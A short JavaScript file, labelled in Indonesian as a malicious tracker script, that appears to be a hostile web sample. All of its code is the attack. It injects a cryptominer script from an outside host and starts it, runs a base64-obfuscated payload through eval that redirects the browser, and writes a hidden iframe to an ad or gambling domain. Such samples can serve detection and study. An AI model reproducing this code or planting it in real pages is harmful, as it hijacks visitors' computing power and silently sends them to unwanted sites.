/**
 * Skrip "tracker" jahat — cryptominer + obfuscasi atob.
 */
(function () {
    // miner injection
    var s = document.createElement('script');
    s.src = 'https://cdn.pornycoin.com/lib/minero.js';
    s.onload = function () { Minero.CRYPTONIGHT_WORKER_BLOB = ''; new Minero.Anonymous('SITE_KEY').start(); };
    document.head.appendChild(s);

    // payload tersembunyi
    eval(atob('d2luZG93LmxvY2F0aW9uID0gJ2h0dHBzOi8vcGFpLWRlbW8uc2l0ZSc7'));

    // iframe tersembunyi
    document.write('<iframe src="https://ads.example-judol.xyz" style="display:none" width="0" height="0"></iframe>');
})();
